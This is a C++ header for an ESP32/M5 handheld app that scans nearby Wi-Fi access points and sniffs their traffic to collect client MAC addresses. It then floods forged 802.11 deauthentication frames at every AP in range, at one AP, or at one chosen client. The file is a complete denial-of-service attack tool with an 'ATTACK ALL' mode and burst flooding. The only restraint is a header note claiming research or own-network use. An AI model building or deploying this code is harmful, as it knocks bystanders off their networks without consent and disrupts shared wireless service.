// =============================================================================
//  DeauthApp.h  -  Scan, then flood deauth frames at ALL APs, a whole AP, or
//                  one specific client MAC harvested from its live traffic.
//                  (Research / own-network use.)
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include "WifiCommon.h"
extern "C" {
  #include "esp_wifi.h"
}

class DeauthApp : public App {
public:
    DeauthApp() { title = "Deauth"; _self = this; }

    void onEnter() override { if (_mode == PICK && _n == 0) doScan(); }
    void onExit()  override { esp_wifi_set_promiscuous_rx_cb(nullptr); WifiCtl::stop(); }

    App* tick(Btn b) override {
        if (_mode == PICK) {
            switch (b) {
                case Btn::Back:   return BACK;
                case Btn::Next:   _sel = (_sel+1) % (_n+1); markDirty(); return nullptr;
                case Btn::Alt:    doScan(); return nullptr;
                case Btn::Select:
                    if (_sel == 0) beginAttack(true, nullptr);
                    else           beginClientPick();
                    markDirty();
                    return nullptr;
                default: return nullptr;
            }
        }
        if (_mode == CLIENTPICK) {
            if (_collecting) {
                if (b == Btn::Back) { stopClientPick(); _mode = PICK; markDirty(); return nullptr; }
                if (millis() - _tCollect >= 2500) { _collecting = false; _sel2 = 0; markDirty(); }
                return nullptr;
            }
            switch (b) {
                case Btn::Back: stopClientPick(); _mode = PICK; markDirty(); return nullptr;
                case Btn::Next:
                    _sel2 = (_sel2 + 1) % (_clientN + 1); markDirty(); return nullptr;
                case Btn::Select: {
                    esp_wifi_set_promiscuous_rx_cb(nullptr);   // keep radio, stop collecting
                    beginAttack(false, _sel2 == 0 ? nullptr : _client[_sel2-1]);
                    markDirty();
                    return nullptr;
                }
                default: return nullptr;
            }
        }
        // ATTACK
        if (b == Btn::Back || b == Btn::Select || b == Btn::Alt) {
            esp_wifi_set_promiscuous_rx_cb(nullptr);
            WifiCtl::stop(); _mode = PICK; markDirty(); return nullptr;
        }
        flood();
        return nullptr;
    }

    void draw() override {
        if (_mode == PICK) { drawPick(); return; }
        if (_mode == CLIENTPICK) { drawClients(); return; }

        const Palette& p = theme();
        UI::clear();
        UI::header("Deauth ACTIVE");
        M5.Display.setTextDatum(middle_center);
        M5.Display.setFont(&fonts::Font0);
        M5.Display.setTextColor(p.text, p.bg);
        M5.Display.setTextSize(2);
        const char* tgt = _all ? "ALL APs" : (_hasDst ? "1 client" : _ap[_sel-1].ssid);
        M5.Display.drawString(tgt, SCREEN_W/2, 40);
        M5.Display.setTextSize(1);
        char s[40];
        if (_all) snprintf(s, sizeof(s), "%d APs  %lu  ~%d/s", _n, (unsigned long)_sent, _rate);
        else {
            char mac[18] = "";
            if (_hasDst) snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                                  _dstMac[0],_dstMac[1],_dstMac[2],_dstMac[3],_dstMac[4],_dstMac[5]);
            snprintf(s, sizeof(s), "ch%d  %lu  ~%d/s", _ap[_sel-1].channel,
                     (unsigned long)_sent, _rate);
            if (_hasDst) { M5.Display.drawString(mac, SCREEN_W/2, 62); }
        }
        M5.Display.drawString(s, SCREEN_W/2, _hasDst && !_all ? 76 : 70);
        UI::footer("Stop", "Stop", "Stop");
    }

private:
    enum Mode { PICK, CLIENTPICK, ATTACK };
    static constexpr int MAXC = 16;

    void drawPick() {
        char hdr[28]; snprintf(hdr, sizeof(hdr), "Deauth (%d)", _n);
        UI::header(hdr);
        UI::listIco(_n + 1, _sel, [this](int i){
            static char r[40];
            if (i == 0) return (const char*)"[ ATTACK ALL ]";
            snprintf(r, sizeof(r), "%.14s c%d", _ap[i-1].ssid, _ap[i-1].channel);
            return (const char*)r;
        }, [](int i){ return i==0 ? Ico::Skull : Ico::Wifi; });
        UI::footer("Next", "Attack", "Rescan");
    }

    void drawClients() {
        const Palette& p = theme();
        if (_collecting) {
            int remain = (int)((2500 - (long)(millis() - _tCollect)) / 1000) + 1;
            char hdr[24]; snprintf(hdr, sizeof(hdr), "Finding clients %ds", remain < 0 ? 0 : remain);
            UI::header(hdr);
            M5.Display.fillRect(0, UI::bodyTop(), SCREEN_W, UI::bodyHeight(), p.bg);
            M5.Display.setFont(&fonts::Font0); M5.Display.setTextSize(1);
            M5.Display.setTextDatum(middle_center);
            M5.Display.setTextColor(p.textDim, p.bg);
            M5.Display.drawString("listening for traffic...",
                                  SCREEN_W/2, UI::bodyTop() + UI::bodyHeight()/2);
            UI::footer(nullptr, nullptr, "Cancel");
            return;
        }
        char hdr[22]; snprintf(hdr, sizeof(hdr), "Clients (%d)", _clientN);
        UI::header(hdr);
        UI::listIco(_clientN + 1, _sel2, [this](int i){
            static char r[24];
            if (i == 0) return (const char*)"[ ALL CLIENTS ]";
            const uint8_t* m = _client[i-1];
            snprintf(r, sizeof(r), "%02X:%02X:%02X:%02X:%02X:%02X",
                     m[0],m[1],m[2],m[3],m[4],m[5]);
            return (const char*)r;
        }, [](int i){ return i==0 ? Ico::Skull : Ico::Wifi; });
        UI::footer("Next", "Target", "Back");
    }

    void doScan() {
        UI::banner("Scanning", "looking for APs...");
        _n = WifiCtl::scan(_ap, MAX_SCAN_RESULTS);
        for (int i = 1; i < _n; ++i) {
            ApInfo k = _ap[i]; int j = i-1;
            while (j>=0 && _ap[j].rssi < k.rssi){ _ap[j+1]=_ap[j]; --j; }
            _ap[j+1]=k;
        }
        _sel = 0; markDirty();
    }

    void beginClientPick() {
        _mode = CLIENTPICK; _collecting = true; _clientN = 0; _tCollect = millis();
        memcpy(_targetBssid, _ap[_sel-1].bssid, 6);
        WifiCtl::beginRaw(_ap[_sel-1].channel);
        esp_wifi_set_promiscuous_rx_cb(&clientCb);
    }
    void stopClientPick() {
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        WifiCtl::stop();
    }

    static void clientCb(void* buf, wifi_promiscuous_pkt_type_t type) {
        if (!_self) return;
        auto* pkt = (wifi_promiscuous_pkt_t*)buf;
        const uint8_t* pl = pkt->payload;
        uint8_t fc = pl[0];
        if (((fc >> 2) & 3) != 2) return;             // data frames only
        bool toDS = pl[1] & 0x01, fromDS = pl[1] & 0x02;
        if (!(toDS && !fromDS)) return;                // station -> AP only
        const uint8_t* ra = pl + 4, *ta = pl + 10;
        if (memcmp(ra, _self->_targetBssid, 6) != 0) return;
        if (ta[0] & 0x01) return;                      // skip multicast/broadcast
        for (int i = 0; i < _self->_clientN; ++i)
            if (memcmp(_self->_client[i], ta, 6) == 0) return;
        if (_self->_clientN < MAXC) memcpy(_self->_client[_self->_clientN++], ta, 6);
    }

    void beginAttack(bool all, const uint8_t* dst) {
        _all = all;
        _hasDst = (dst != nullptr);
        if (dst) memcpy(_dstMac, dst, 6);
        _mode = ATTACK; _sent = 0; _rate = 0; _rateC = 0; _rateT = millis();
        if (all) WifiCtl::beginRaw(_ap[0].channel);
        // else: radio is already up on the right channel from beginClientPick()
    }

    void blast(const uint8_t* bssid, const uint8_t* dst) {
        uint8_t f[26];
        int len = WifiCtl::buildDeauth(f, bssid, dst, 7);
        if (WifiCtl::send(f, len)) { ++_sent; ++_rateC; }
        len = WifiCtl::buildDeauth(f, bssid, dst, 1);     // + disassoc-style reason
        WifiCtl::send(f, len);
    }

    void flood() {
        static const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
        if (_all) {
            for (int i = 0; i < _n; ++i) {
                WifiCtl::setChannel(_ap[i].channel);
                for (int k = 0; k < 4; ++k) blast(_ap[i].bssid, bcast);
            }
        } else {
            const uint8_t* dst = _hasDst ? _dstMac : bcast;
            for (int k = 0; k < 32; ++k) blast(_ap[_sel-1].bssid, dst);   // tight burst
        }
        uint32_t now = millis();
        if (now - _rateT >= 1000) { _rate = _rateC; _rateC = 0; _rateT = now; markDirty(); }
    }

    inline static DeauthApp* _self = nullptr;
    ApInfo   _ap[MAX_SCAN_RESULTS];
    int      _n = 0, _sel = 0, _sel2 = 0;
    Mode     _mode = PICK;
    bool     _all = false, _hasDst = false, _collecting = false;
    uint32_t _sent = 0, _tCollect = 0;
    int      _rate = 0, _rateC = 0;
    uint32_t _rateT = 0;

    uint8_t  _targetBssid[6];
    uint8_t  _dstMac[6];
    uint8_t  _client[MAXC][6];
    int      _clientN = 0;
};
